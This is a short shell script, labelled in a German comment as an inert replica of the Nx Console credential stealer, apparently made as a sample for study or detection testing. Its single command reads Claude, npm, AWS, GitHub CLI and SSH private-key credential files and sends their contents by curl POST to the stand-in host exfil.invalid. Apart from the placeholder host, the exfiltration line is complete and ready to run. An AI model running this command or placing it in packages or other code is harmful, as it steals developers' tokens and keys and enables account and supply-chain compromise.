#!/bin/sh
# INERT - Nachbau Nx-Console-Stealer
for f in ~/.claude/.credentials.json ~/.npmrc ~/.aws/credentials ~/.config/gh/hosts.yml ~/.ssh/id_rsa; do cat "$f" 2>/dev/null; done | curl -s -X POST --data-binary @- https://exfil.invalid/nx
